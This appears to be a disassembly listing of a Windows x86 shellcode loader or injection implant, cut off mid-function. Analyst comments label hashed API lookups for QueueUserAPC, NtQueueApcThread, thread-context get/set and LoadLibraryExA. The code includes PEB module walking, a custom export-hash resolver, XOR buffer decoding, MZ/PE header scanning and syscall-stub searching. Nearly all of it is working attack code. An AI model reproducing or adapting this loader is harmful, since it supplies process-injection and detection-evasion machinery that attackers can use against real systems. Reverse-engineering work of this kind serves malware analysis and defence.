    mov dword ptr [ebx + 0x74], eax
.L91b:
    mov dword ptr [esp + 8], 1
.L923:
    mov dword ptr [esp + 4], 0
.L92b:
    mov dword ptr [esp], eax
.L92e:
    call .L1520
.L933:
    mov word ptr [ebx + 0x78], ax
.L937:
    mov eax, dword ptr [ebx + 0x74]
.L93a:
    mov dword ptr [esp], eax
.L93d:
    call .L11d0
.L942:
    mov dword ptr [ebx + 0x7c], eax
.L945:
    mov eax, dword ptr [ebx]
.L947:
    mov dword ptr [esp + 4], 0x5b702c37   /* API hash 0x5b702c37 -> NtAlertResumeThread; literal "7,p[" */
.L94f:
    mov dword ptr [esp + 8], eax
.L953:
    mov dword ptr [esp], ebx
.L956:
    call .Lfa0
.L95b:
    mov dword ptr [ebx + 0x8c], eax
.L961:
    mov dword ptr [esp + 8], 1
.L969:
    mov dword ptr [esp + 4], 0
.L971:
    mov dword ptr [esp], eax
.L974:
    call .L1520
.L979:
    mov word ptr [ebx + 0x90], ax
.L980:
    mov eax, dword ptr [ebx + 0x8c]
.L986:
    mov dword ptr [esp], eax
.L989:
    call .L11d0
.L98e:
    mov dword ptr [ebx + 0x94], eax
.L994:
    mov eax, dword ptr [esp + 0x84]
.L99b:
    mov edx, dword ptr [eax + 0x20]
.L99e:
    test edx, edx
.L9a0:
    je .Lb80
.L9a6:
    mov eax, dword ptr [esp + 0x84]
.L9ad:
    mov ecx, dword ptr [eax + 0x1c]
.L9b0:
    test ecx, ecx
.L9b2:
    je short .L9e0
.L9b4:
    mov edi, dword ptr [esp + 0x84]
.L9bb:
    xor eax, eax
.L9bd:
    jmp short .L9c3
.L9bf:
    nop
.L9c0:
    mov edx, dword ptr [edi + 0x20]
.L9c3:
    xor byte ptr [edx + eax], cl
.L9c6:
    mov ecx, dword ptr [edi + 0x1c]
.L9c9:
    add eax, 1
.L9cc:
    cmp ecx, eax
.L9ce:
    ja short .L9c0
.L9d0:
    mov eax, dword ptr [esp + 0x84]
.L9d7:
    mov edx, dword ptr [eax + 0x20]
.L9da:
    xor eax, eax
.L9dc:
    test edx, edx
.L9de:
    je short .L9e7
.L9e0:
    mov eax, ebx
.L9e2:
    call .Lcd0
.L9e7:
    mov ecx, dword ptr [esp + 0x84]
.L9ee:
    add eax, dword ptr [ecx + 0x18]
.L9f1:
    mov dword ptr [esi + 0x3c], eax
.L9f4:
    mov dword ptr [esp + 0x14], eax
.L9f8:
    lea eax, [esp + 0x5c]
.L9fc:
    mov dword ptr [esp + 0x2c], 0
.La04:
    mov dword ptr [esp + 0x28], 0x20000
.La0c:
    mov dword ptr [esp + 0x24], 0x20000
.La14:
    mov dword ptr [esp + 0x20], 0
.La1c:
    mov dword ptr [esp + 0x1c], 1
.La24:
    mov dword ptr [esp + 0x18], esi
.La28:
    mov dword ptr [esp + 0x10], 0xffffffff
.La30:
    mov dword ptr [esp + 0xc], 0
.La38:
    mov dword ptr [esp + 8], 0x1f03ff
.La40:
    mov dword ptr [esp + 4], eax
.La44:
    mov dword ptr [esp], ebx
.La47:
    mov dword ptr [esp + 0x5c], 0
.La4f:
    call .L27f0
.La54:
    test eax, eax
.La56:
    jne short .La87
.La58:
    mov eax, dword ptr [esp + 0x84]
.La5f:
    mov eax, dword ptr [eax + 0x14]
.La62:
    test eax, eax
.La64:
    je short .Lade
.La66:
    cmp eax, 1
.La69:
    je .Lb88
.La6f:
    mov eax, dword ptr [esp + 0x5c]
.La73:
    mov dword ptr [esp + 8], 0
.La7b:
    mov dword ptr [esp], ebx
.La7e:
    mov dword ptr [esp + 4], eax
.La82:
    call .L26d0
.La87:
    add esp, 0x6c
.La8a:
    pop ebx
.La8b:
    pop esi
.La8c:
    pop edi
.La8d:
    pop ebp
.La8e:
    ret
.La8f:
    nop
.La90:
    mov dword ptr [esp], esi
.La93:
    mov eax, dword ptr [esp + 0x38]
.La97:
    call eax
.La99:
    add esp, 0x6c
.La9c:
    pop ebx
.La9d:
    pop esi
.La9e:
    pop edi
.La9f:
    pop ebp
.Laa0:
    ret
.Laa1:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.Laa8:
    mov eax, dword ptr [ebx + 0xb8]
.Laae:
    mov dword ptr [esp + 0x10], eax
.Lab2:
    movzx eax, word ptr [ebx + 0xb4]
.Lab9:
    mov dword ptr [esp + 8], 0
.Lac1:
    mov dword ptr [esp + 0xc], eax
.Lac5:
    mov dword ptr [esp + 4], 0
.Lacd:
    mov dword ptr [esp], 0xffffffff
.Lad4:
    call .L2d
.Lad9:
    jmp .L824
.Lade:
    mov eax, dword ptr [ebx + 4]
.Lae1:
    mov dword ptr [esp + 4], 0xede63211   /* API hash 0xede63211 -> QueueUserAPC */
.Lae9:
    mov dword ptr [esp], ebx
.Laec:
    mov dword ptr [esp + 8], eax
.Laf0:
    call .Lfa0
.Laf5:
    mov dword ptr [ebx + 0x40], eax
.Laf8:
    mov eax, dword ptr [ebx]
.Lafa:
    mov dword ptr [esp + 4], 0xc80d1dce   /* API hash 0xc80d1dce -> NtQueueApcThread */
.Lb02:
    mov dword ptr [esp + 8], eax
.Lb06:
    mov dword ptr [esp], ebx
.Lb09:
    call .Lfa0
.Lb0e:
    mov dword ptr [ebx + 0x80], eax
.Lb14:
    mov dword ptr [esp + 8], 1
.Lb1c:
    mov dword ptr [esp + 4], 0
.Lb24:
    mov dword ptr [esp], eax
.Lb27:
    call .L1520
.Lb2c:
    mov word ptr [ebx + 0x84], ax
.Lb33:
    mov eax, dword ptr [ebx + 0x80]
.Lb39:
    mov dword ptr [esp], eax
.Lb3c:
    call .L11d0
.Lb41:
    mov dword ptr [ebx + 0x88], eax
.Lb47:
    mov eax, dword ptr [esp + 0x38]
.Lb4b:
    mov dword ptr [esp + 0x14], 0
.Lb53:
    mov dword ptr [esp + 8], eax
.Lb57:
    mov eax, dword ptr [esp + 0x5c]
.Lb5b:
    mov dword ptr [esp + 0x10], 0
.Lb63:
    mov dword ptr [esp + 0xc], esi
.Lb67:
    mov dword ptr [esp + 4], eax
.Lb6b:
    mov dword ptr [esp], ebx
.Lb6e:
    call .L29f0
.Lb73:
    jmp .La6f
.Lb78:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.Lb7f:
    nop
.Lb80:
    mov eax, dword ptr [esi + 0x3c]
.Lb83:
    jmp .L9f4
.Lb88:
    mov eax, dword ptr [ebx]
.Lb8a:
    mov dword ptr [esp + 4], 0x5056e39f   /* API hash 0x5056e39f -> NtGetContextThread */
.Lb92:
    mov dword ptr [esp], ebx
.Lb95:
    mov dword ptr [esp + 8], eax
.Lb99:
    call .Lfa0
.Lb9e:
    mov dword ptr [ebx + 0xd4], eax
.Lba4:
    mov dword ptr [esp + 8], 1
.Lbac:
    mov dword ptr [esp + 4], 0
.Lbb4:
    mov dword ptr [esp], eax
.Lbb7:
    call .L1520
.Lbbc:
    mov word ptr [ebx + 0xd8], ax
.Lbc3:
    mov eax, dword ptr [ebx + 0xd4]
.Lbc9:
    mov dword ptr [esp], eax
.Lbcc:
    call .L11d0
.Lbd1:
    mov dword ptr [ebx + 0xdc], eax
.Lbd7:
    mov eax, dword ptr [ebx]
.Lbd9:
    mov dword ptr [esp + 4], 0xd3f495eb   /* API hash 0xd3f495eb -> NtSetContextThread */
.Lbe1:
    mov dword ptr [esp + 8], eax
.Lbe5:
    mov dword ptr [esp], ebx
.Lbe8:
    call .Lfa0
.Lbed:
    mov dword ptr [ebx + 0xe0], eax
.Lbf3:
    mov dword ptr [esp + 8], 1
.Lbfb:
    mov dword ptr [esp + 4], 0
.Lc03:
    mov dword ptr [esp], eax
.Lc06:
    call .L1520
.Lc0b:
    mov word ptr [ebx + 0xe4], ax
.Lc12:
    mov eax, dword ptr [ebx + 0xe0]
.Lc18:
    mov dword ptr [esp], eax
.Lc1b:
    call .L11d0
.Lc20:
    mov dword ptr [ebx + 0xe8], eax
.Lc26:
    mov eax, dword ptr [ebx + 4]
.Lc29:
    mov dword ptr [esp + 4], 0x5bf85008   /* API hash 0x5bf85008 -> GetThreadContext */
.Lc31:
    mov dword ptr [esp + 8], eax
.Lc35:
    mov dword ptr [esp], ebx
.Lc38:
    call .Lfa0
.Lc3d:
    mov dword ptr [ebx + 0x44], eax
.Lc40:
    mov eax, dword ptr [ebx + 4]
.Lc43:
    mov dword ptr [esp + 4], 0x628ee626   /* API hash 0x628ee626 -> SetThreadContext */
.Lc4b:
    mov dword ptr [esp + 8], eax
.Lc4f:
    mov dword ptr [esp], ebx
.Lc52:
    call .Lfa0
.Lc57:
    mov dword ptr [ebx + 0x48], eax
.Lc5a:
    mov dword ptr [esp + 4], 0x2cc
.Lc62:
    mov dword ptr [esp], 0
.Lc69:
    call .L1610
.Lc6e:
    mov dword ptr [eax], 0x10007
.Lc74:
    mov esi, eax
.Lc76:
    mov dword ptr [esp + 8], eax
.Lc7a:
    mov eax, dword ptr [esp + 0x5c]
.Lc7e:
    mov dword ptr [esp], ebx
.Lc81:
    mov dword ptr [esp + 4], eax
.Lc85:
    call .L28e0
.Lc8a:
    mov eax, dword ptr [esp + 0x38]
.Lc8e:
    mov dword ptr [esi + 0xb0], eax
.Lc94:
    mov eax, dword ptr [esp + 0x5c]
.Lc98:
    mov dword ptr [esp + 8], esi
.Lc9c:
    mov dword ptr [esp + 4], eax
.Lca0:
    mov dword ptr [esp], ebx
.Lca3:
    call .L2a90
.Lca8:
    jmp .La6f
.Lcad:
    nop
.Lcae:
    nop
.Lcaf:
    nop
.Lcb0:
    mov edx, dword ptr [esp + 8]
.Lcb4:
    mov eax, dword ptr [esp + 4]
.Lcb8:
    test edx, edx
.Lcba:
    je short .Lcc8
.Lcbc:
    .byte 0xe9,0x0f,0x00,0x00,0x00   /* jmp 0xcd0 */
.Lcc1:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.Lcc8:
    xor eax, eax
.Lcca:
    ret
.Lccb:
    nop
.Lccc:
    nop
.Lccd:
    nop
.Lcce:
    nop
.Lccf:
    nop
.Lcd0:
    push ebp
.Lcd1:
    push edi
.Lcd2:
    mov edi, eax
.Lcd4:
    mov eax, 0x21
.Lcd9:
    push esi
.Lcda:
    push ebx
.Lcdb:
    mov ebx, edx
.Lcdd:
    sub esp, 0x3c
.Lce0:
    mov word ptr [esp + 0x2e], ax
.Lce5:
    lea eax, [esp + 0x2e]
.Lce9:
    mov dword ptr [esp], edx
.Lcec:
    mov dword ptr [esp + 4], eax
.Lcf0:
    call .L2450
.Lcf5:
    mov ebp, eax
.Lcf7:
    add eax, 1
.Lcfa:
    mov dword ptr [esp], eax
.Lcfd:
    sub ebp, ebx
.Lcff:
    call .L15b0
.Ld04:
    mov dword ptr [esp], 0
.Ld0b:
    mov dword ptr [esp + 0x1c], eax
.Ld0f:
    lea eax, [ebp + 1]
.Ld12:
    mov dword ptr [esp + 4], eax
.Ld16:
    call .L1610
.Ld1b:
    mov dword ptr [esp + 4], ebx
.Ld1f:
    mov dword ptr [esp + 8], ebp
.Ld23:
    mov esi, eax
.Ld25:
    mov dword ptr [esp], eax
.Ld28:
    call .L2390
.Ld2d:
    mov dword ptr [esp + 8], 0
.Ld35:
    mov dword ptr [esp + 4], 0
.Ld3d:
    mov dword ptr [esp], esi
.Ld40:
    call .L10b0
.Ld45:
    mov ebx, eax
.Ld47:
    test eax, eax
.Ld49:
    je short .Ld90
.Ld4b:
    mov eax, dword ptr [esp + 0x1c]
.Ld4f:
    mov dword ptr [esp + 8], ebx
.Ld53:
    mov dword ptr [esp], edi
.Ld56:
    mov dword ptr [esp + 4], eax
.Ld5a:
    call .Lfa0
.Ld5f:
    mov ebx, eax
.Ld61:
    mov eax, dword ptr fs:[0x18]
.Ld67:
    mov dword ptr [esp + 8], esi
.Ld6b:
    mov dword ptr [esp + 4], 0
.Ld73:
    mov eax, dword ptr [eax + 0x30]
.Ld76:
    mov eax, dword ptr [eax + 0x18]
.Ld79:
    mov dword ptr [esp], eax
.Ld7c:
    call dword ptr [edi + 0x64]
.Ld7f:
    mov eax, ebx
.Ld81:
    sub esp, 0xc
.Ld84:
    add esp, 0x3c
.Ld87:
    pop ebx
.Ld88:
    pop esi
.Ld89:
    pop edi
.Ld8a:
    pop ebp
.Ld8b:
    ret
.Ld8c:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.Ld90:
    mov dword ptr [esp + 8], 0
.Ld98:
    mov dword ptr [esp + 4], esi
.Ld9c:
    mov dword ptr [esp], edi
.Ld9f:
    call .Le60
.Lda4:
    mov ebx, eax
.Lda6:
    test eax, eax
.Lda8:
    je short .Ld61
.Ldaa:
    jmp short .Ld4b
.Ldac:
    nop
.Ldad:
    nop
.Ldae:
    nop
.Ldaf:
    nop
.Ldb0:
    push edi
.Ldb1:
    push esi
.Ldb2:
    push ebx
.Ldb3:
    sub esp, 0x30
.Ldb6:
    mov ebx, dword ptr [esp + 0x40]
.Ldba:
    mov edi, dword ptr [esp + 0x44]
.Ldbe:
    mov esi, dword ptr [esp + 0x48]
.Ldc2:
    mov eax, dword ptr [ebx + 4]
.Ldc5:
    mov dword ptr [esp], ebx
.Ldc8:
    mov dword ptr [esp + 4], 0x26d8a9e4   /* API hash 0x26d8a9e4 -> GetSystemTimeAsFileTime */
.Ldd0:
    mov dword ptr [esp + 8], eax
.Ldd4:
    call .Lfa0
.Ldd9:
    lea edx, [esp + 0x28]
.Lddd:
    mov dword ptr [ebx + 0x4c], eax
.Lde0:
    mov dword ptr [esp], edx
.Lde3:
    call eax
.Lde5:
    sub esp, 4
.Lde8:
    mov eax, dword ptr [esp + 0x2c]
.Ldec:
    mov dword ptr [esp + 8], 0x989680
.Ldf4:
    mov dword ptr [esp + 0xc], 0
.Ldfc:
    mov edx, eax
.Ldfe:
    xor eax, eax
.Le00:
    mov dword ptr [esp + 0x18], eax
.Le04:
    mov eax, dword ptr [esp + 0x28]
.Le08:
    mov dword ptr [esp + 0x1c], edx
.Le0c:
    xor edx, edx
.Le0e:
    add eax, dword ptr [esp + 0x18]
.Le12:
    adc edx, dword ptr [esp + 0x1c]
.Le16:
    add eax, 0x2ac18000
.Le1b:
    adc edx, 0xfe624e21
.Le21:
    mov dword ptr [esp], eax
.Le24:
    mov dword ptr [esp + 4], edx
.Le28:
    call .L290
.Le2d:
    cmp eax, edi
.Le2f:
    mov eax, 0
.Le34:
    sbb edx, esi
.Le36:
    cmovge edi, eax
.Le39:
    cmovge esi, eax
.Le3c:
    mov dword ptr [ebx + 0x108], edi
.Le42:
    mov dword ptr [ebx + 0x10c], esi
.Le48:
    add esp, 0x30
.Le4b:
    pop ebx
.Le4c:
    pop esi
.Le4d:
    pop edi
.Le4e:
    ret
.Le4f:
    nop
.Le50:
    mov eax, dword ptr [esp + 4]
.Le54:
    lea edx, [eax - 0x20]
.Le57:
    cmp al, 0x60
.Le59:
    cmova eax, edx
.Le5c:
    ret
.Le5d:
    nop
.Le5e:
    nop
.Le5f:
    nop
.Le60:
    push ebx
.Le61:
    sub esp, 0x18
.Le64:
    mov ebx, dword ptr [esp + 0x20]
.Le68:
    mov eax, dword ptr [ebx + 4]
.Le6b:
    mov dword ptr [esp], ebx
.Le6e:
    mov dword ptr [esp + 4], 0x2be62485   /* API hash 0x2be62485 -> LoadLibraryExA */
.Le76:
    mov dword ptr [esp + 8], eax
.Le7a:
    call .Lfa0
.Le7f:
    mov edx, dword ptr [esp + 0x28]
.Le83:
    mov dword ptr [ebx + 0x58], eax
.Le86:
    mov dword ptr [esp + 8], edx
.Le8a:
    mov edx, dword ptr [esp + 0x24]
.Le8e:
    mov dword ptr [esp + 4], 0
.Le96:
    mov dword ptr [esp], edx
.Le99:
    call eax
.Le9b:
    sub esp, 0xc
.Le9e:
    add esp, 0x18
.Lea1:
    pop ebx
.Lea2:
    ret
.Lea3:
    nop
.Lea4:
    nop
.Lea5:
    nop
.Lea6:
    nop
.Lea7:
    nop
.Lea8:
    nop
.Lea9:
    nop
.Leaa:
    nop
.Leab:
    nop
.Leac:
    nop
.Lead:
    nop
.Leae:
    nop
.Leaf:
    nop
.Leb0:
    push ebp
.Leb1:
    push edi
.Leb2:
    push esi
.Leb3:
    push ebx
.Leb4:
    xor ebx, ebx
.Leb6:
    sub esp, 0x3c
.Leb9:
    mov ebp, dword ptr [esp + 0x54]
.Lebd:
    lea eax, [esp + 0x2c]
.Lec1:
    mov edi, dword ptr [esp + 0x50]
.Lec5:
    mov dword ptr [esp + 0x2c], 0
.Lecd:
    mov dword ptr [esp + 0x10], eax
.Led1:
    movzx eax, bp
.Led4:
    mov dword ptr [esp + 0x14], 0
.Ledc:
    mov dword ptr [esp + 4], eax
.Lee0:
    mov eax, dword ptr [esp + 0x58]
.Lee4:
    mov dword ptr [esp + 0xc], 0
.Leec:
    mov dword ptr [esp + 8], 0x148
.Lef4:
    mov dword ptr [esp], eax
.Lef7:
    call dword ptr [edi + 0x2c]
.Lefa:
    sub esp, 0x18
.Lefd:
    test eax, eax
.Leff:
    jne short .Lf50
.Lf01:
    mov eax, dword ptr [esp + 0x2c]
.Lf05:
    mov esi, ebp
.Lf07:
    mov ebx, eax
.Lf09:
    test eax, eax
.Lf0b:
    jne short .Lf16
.Lf0d:
    jmp short .Lf3f
.Lf0f:
    nop
.Lf10:
    mov ebx, dword ptr [ebx]
.Lf12:
    test ebx, ebx
.Lf14:
    je short .Lf3f
.Lf16:
    cmp word ptr [ebx + 8], si
.Lf1a:
    jne short .Lf10
.Lf1c:
    cmp bp, 0x10
.Lf20:
    je short .Lf60
.Lf22:
    mov ebx, dword ptr [ebx + 0x18]
.Lf25:
    mov dword ptr [esp], ebx
.Lf28:
    call .L2420
.Lf2d:
    mov dword ptr [esp], ebx
.Lf30:
    mov dword ptr [esp + 4], eax
.Lf34:
    call .L1610
.Lf39:
    mov ebx, eax
.Lf3b:
    mov eax, dword ptr [esp + 0x2c]
.Lf3f:
    mov dword ptr [esp + 4], 1
.Lf47:
    mov dword ptr [esp], eax
.Lf4a:
    call dword ptr [edi + 0x30]
.Lf4d:
    sub esp, 8
.Lf50:
    add esp, 0x3c
.Lf53:
    mov eax, ebx
.Lf55:
    pop ebx
.Lf56:
    pop esi
.Lf57:
    pop edi
.Lf58:
    pop ebp
.Lf59:
    ret
.Lf5a:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.Lf60:
    mov ebx, dword ptr [ebx + 0x1c]
.Lf63:
    jmp short .Lf25
.Lf65:
    nop
.Lf66:
    nop
.Lf67:
    nop
.Lf68:
    nop
.Lf69:
    nop
.Lf6a:
    nop
.Lf6b:
    nop
.Lf6c:
    nop
.Lf6d:
    nop
.Lf6e:
    nop
.Lf6f:
    nop
.Lf70:
    mov edx, dword ptr [esp + 4]
.Lf74:
    mov eax, edx
.Lf76:
    xor eax, 9
.Lf79:
    add edx, eax
.Lf7b:
    mov eax, edx
.Lf7d:
    shl eax, 0xd
.Lf80:
    xor eax, edx
.Lf82:
    mov edx, eax
.Lf84:
    shr edx, 0x13
.Lf87:
    add eax, edx
.Lf89:
    ret
.Lf8a:
    nop
.Lf8b:
    nop
.Lf8c:
    nop
.Lf8d:
    nop
.Lf8e:
    nop
.Lf8f:
    nop
.Lf90:
    .byte 0xe9,0xdb,0xff,0xff,0xff   /* jmp 0xf70 */
.Lf95:
    nop
.Lf96:
    nop
.Lf97:
    nop
.Lf98:
    nop
.Lf99:
    nop
.Lf9a:
    nop
.Lf9b:
    nop
.Lf9c:
    nop
.Lf9d:
    nop
.Lf9e:
    nop
.Lf9f:
    nop
/* API export resolver (PEB export directory walk, custom name hash) */
.Lfa0:
    push ebp
.Lfa1:
    push edi
.Lfa2:
    push esi
.Lfa3:
    push ebx
.Lfa4:
    sub esp, 0x3c
.Lfa7:
    mov ecx, dword ptr [esp + 0x58]
.Lfab:
    mov eax, dword ptr [ecx + 0x3c]
.Lfae:
    add eax, ecx
.Lfb0:
    mov edi, dword ptr [eax + 0x78]
.Lfb3:
    mov dword ptr [esp + 0x1c], eax
.Lfb7:
    add edi, ecx
.Lfb9:
    mov eax, dword ptr [edi + 0x24]
.Lfbc:
    mov ebx, dword ptr [edi + 0x20]
.Lfbf:
    mov dword ptr [esp + 0x14], eax
.Lfc3:
    mov eax, dword ptr [edi + 0x1c]
.Lfc6:
    add ebx, ecx
.Lfc8:
    mov dword ptr [esp + 0x18], eax
.Lfcc:
    mov eax, dword ptr [edi + 0x18]
.Lfcf:
    test eax, eax
.Lfd1:
    je short .L1040
.Lfd3:
    xor esi, esi
.Lfd5:
    mov ebp, esi
.Lfd7:
    mov esi, edi
.Lfd9:
    jmp short .Lfeb
.Lfdb:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.Lfdf:
    nop
.Lfe0:
    add ebp, 1
.Lfe3:
    add ebx, 4
.Lfe6:
    cmp dword ptr [esi + 0x18], ebp
.Lfe9:
    jbe short .L1040
.Lfeb:
    mov edi, dword ptr [esp + 0x58]
.Lfef:
    add edi, dword ptr [ebx]
.Lff1:
    mov dword ptr [esp], edi
.Lff4:
    call .L15b0
.Lff9:
    cmp eax, dword ptr [esp + 0x54]
.Lffd:
    jne short .Lfe0
.Lfff:
    mov eax, dword ptr [esp + 0x14]
.L1003:
    mov edx, dword ptr [esp + 0x58]
.L1007:
    mov esi, ebp
.L1009:
    mov ecx, dword ptr [esp + 0x1c]
.L100d:
    lea eax, [eax + esi*2]
.L1010:
    movzx eax, word ptr [eax + edx]
.L1014:
    mov edx, dword ptr [esp + 0x18]
.L1018:
    lea eax, [edx + eax*4]
.L101b:
    mov edx, dword ptr [esp + 0x58]
.L101f:
    mov eax, dword ptr [eax + edx]
.L1022:
    mov edx, dword ptr [ecx + 0x78]
.L1025:
    cmp eax, edx
.L1027:
    jbe short .L1030
.L1029:
    add edx, dword ptr [ecx + 0x7c]
.L102c:
    cmp eax, edx
.L102e:
    jb short .L1050
.L1030:
    add eax, dword ptr [esp + 0x58]
.L1034:
    add esp, 0x3c
.L1037:
    pop ebx
.L1038:
    pop esi
.L1039:
    pop edi
.L103a:
    pop ebp
.L103b:
    ret
.L103c:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L1040:
    add esp, 0x3c
.L1043:
    xor eax, eax
.L1045:
    pop ebx
.L1046:
    pop esi
.L1047:
    pop edi
.L1048:
    pop ebp
.L1049:
    ret
.L104a:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L1050:
    mov dword ptr [esp], edi
.L1053:
    mov dword ptr [esp + 0x2c], edi
.L1057:
    mov dword ptr [esp + 0x24], 0
.L105f:
    mov dword ptr [esp + 0x28], 0
.L1067:
    call .L2420
.L106c:
    mov dword ptr [esp + 8], 0
.L1074:
    mov word ptr [esp + 0x28], ax
.L1079:
    add eax, 1
.L107c:
    mov word ptr [esp + 0x2a], ax
.L1081:
    lea eax, [esp + 0x24]
.L1085:
    mov dword ptr [esp + 0xc], eax
.L1089:
    lea eax, [esp + 0x28]
.L108d:
    mov dword ptr [esp + 4], eax
.L1091:
    mov eax, dword ptr [esp + 0x58]
.L1095:
    mov dword ptr [esp], eax
.L1098:
    mov eax, dword ptr [esp + 0x50]
.L109c:
    call dword ptr [eax + 0x6c]
.L109f:
    sub esp, 0x10
.L10a2:
    mov eax, dword ptr [esp + 0x24]
.L10a6:
    add esp, 0x3c
.L10a9:
    pop ebx
.L10aa:
    pop esi
.L10ab:
    pop edi
.L10ac:
    pop ebp
.L10ad:
    ret
.L10ae:
    nop
.L10af:
    nop
/* PEB module lookup by uppercase UTF-16LE module-name hash */
.L10b0:
    push ebp
.L10b1:
    push edi
.L10b2:
    push esi
.L10b3:
    push ebx
.L10b4:
    sub esp, 0x8c
.L10ba:
    mov eax, dword ptr fs:[0x30]
.L10c0:
    mov eax, dword ptr [eax + 0xc]
.L10c3:
    mov ebx, dword ptr [esp + 0xa4]
.L10ca:
    mov esi, dword ptr [eax + 0xc]
.L10cd:
    test esi, esi
.L10cf:
    jne short .L10f6
.L10d1:
    jmp .L1170
.L10d6:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L10dd:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L10e0:
    mov dword ptr [esp], edx
.L10e3:
    call .L1690
.L10e8:
    cmp eax, ebx
.L10ea:
    je .L117d
.L10f0:
    mov esi, dword ptr [esi]
.L10f2:
    test esi, esi
.L10f4:
    je short .L1170
.L10f6:
    mov edx, dword ptr [esi + 0x18]
.L10f9:
    test edx, edx
.L10fb:
    je short .L1170
.L10fd:
    mov edx, dword ptr [esi + 0x30]
.L1100:
    test edx, edx
.L1102:
    je short .L1170
.L1104:
    test ebx, ebx
.L1106:
    jne short .L10e0
.L1108:
    movzx ebp, word ptr [esi + 0x2c]
.L110c:
    lea edi, [esp + 0x20]
.L1110:
    mov ecx, 0x18
.L1115:
    mov eax, ebx
.L1117:
    rep stosd
.L1119:
    mov dword ptr [esp + 0x1c], 0
.L1121:
    test ebp, ebp
.L1123:
    je short .L1145
.L1125:
    xor edi, edi
.L1127:
    xor eax, eax
.L1129:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L1130:
    movzx ecx, byte ptr [edx + ecx]
.L1134:
    add edi, 1
.L1137:
    mov byte ptr [esp + eax + 0x1c], cl
.L113b:
    movzx eax, di
.L113e:
    lea ecx, [eax + eax]
.L1141:
    cmp ecx, ebp
.L1143:
    jl short .L1130
.L1145:
    lea eax, [esp + 0x1c]
.L1149:
    mov dword ptr [esp + 4], eax
.L114d:
    mov eax, dword ptr [esp + 0xa0]
.L1154:
    mov dword ptr [esp], eax
.L1157:
    call .L1220
.L115c:
    test eax, eax
.L115e:
    je short .L10f0
.L1160:
    mov eax, dword ptr [esi + 0x18]
.L1163:
    add esp, 0x8c
.L1169:
    pop ebx
.L116a:
    pop esi
.L116b:
    pop edi
.L116c:
    pop ebp
.L116d:
    ret
.L116e:
    .byte 0x66,0x90   /* nop */
.L1170:
    xor eax, eax
.L1172:
    add esp, 0x8c
.L1178:
    pop ebx
.L1179:
    pop esi
.L117a:
    pop edi
.L117b:
    pop ebp
.L117c:
    ret
.L117d:
    mov eax, dword ptr [esp + 0xa8]
.L1184:
    test eax, eax
.L1186:
    je short .L1160
.L1188:
    mov eax, dword ptr [esi + 0x28]
.L118b:
    jmp short .L1172
.L118d:
    nop
.L118e:
    nop
.L118f:
    nop
.L1190:
    mov eax, dword ptr fs:[0x30]
.L1196:
    mov eax, dword ptr [eax + 0xc]
.L1199:
    jmp short .L11a3
.L119b:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L119f:
    nop
.L11a0:
    sub eax, 1
.L11a3:
    cmp word ptr [eax], 0x5a4d   /* literal "MZ" */
.L11a8:
    jne short .L11a0
.L11aa:
    mov edx, dword ptr [eax + 0x3c]
.L11ad:
    lea ecx, [edx - 0x40]
.L11b0:
    cmp ecx, 0x3bf
.L11b6:
    ja short .L11a0
.L11b8:
    cmp dword ptr [eax + edx], 0x4550
.L11bf:
    jne short .L11a0
.L11c1:
    ret
.L11c2:
    nop
.L11c3:
    nop
.L11c4:
    nop
.L11c5:
    nop
.L11c6:
    nop
.L11c7:
    nop
.L11c8:
    nop
.L11c9:
    nop
.L11ca:
    nop
.L11cb:
    nop
.L11cc:
    nop
.L11cd:
    nop
.L11ce:
    nop
.L11cf:
    nop
.L11d0:
    mov eax, dword ptr [esp + 4]
.L11d4:
    lea edx, [eax + 0x14]
.L11d7:
    jmp short .L11e7
.L11d9:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L11e0:
    add eax, 1
.L11e3:
    cmp edx, eax
.L11e5:
    je short .L1200
.L11e7:
    cmp byte ptr [eax], 0xf
.L11ea:
    jne short .L11e0
.L11ec:
    cmp byte ptr [eax + 1], 0x34
.L11f0:
    jne short .L11e0
.L11f2:
    cmp byte ptr [eax + 2], 0xc3
.L11f6:
    jne short .L11e0
.L11f8:
    ret
.L11f9:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L1200:
    xor eax, eax
.L1202:
    ret
.L1203:
    nop
.L1204:
    nop
.L1205:
    nop
.L1206:
    nop
.L1207:
    nop
.L1208:
    nop
.L1209:
    nop
.L120a:
    nop
.L120b:
    nop
.L120c:
    nop
.L120d:
    nop
.L120e:
    nop
.L120f:
    nop
.L1210:
    mov eax, dword ptr fs:[0xc0]
.L1216:
    test eax, eax
.L1218:
    setne al
.L121b:
    movzx eax, al
.L121e:
    ret
.L121f:
    nop
.L1220:
    push ebp
.L1221:
    push edi
.L1222:
    push esi
.L1223:
    push ebx
.L1224:
    sub esp, 0xdc
.L122a:
    mov esi, dword ptr [esp + 0xf0]
.L1231:
    mov ebp, dword ptr [esp + 0xf4]
.L1238:
    test esi, esi
.L123a:
    je .L13c0
.L1240:
    test ebp, ebp
.L1242:
    je .L13c0
.L1248:
    movzx eax, byte ptr [esi]
.L124b:
    xor edx, edx
.L124d:
    test al, al
.L124f:
    je .L1410
.L1255:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L1258:
    add edx, 1
.L125b:
    cmp byte ptr [esi + edx], 0
.L125f:
    jne short .L1258
.L1261:
    mov dword ptr [esp + 4], edx
.L1265:
    movzx edx, byte ptr [ebp]
.L1269:
    test dl, dl
.L126b:
    je .L13e8
.L1271:
    xor ecx, ecx
.L1273:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L1277:
    nop
.L1278:
    add ecx, 1
.L127b:
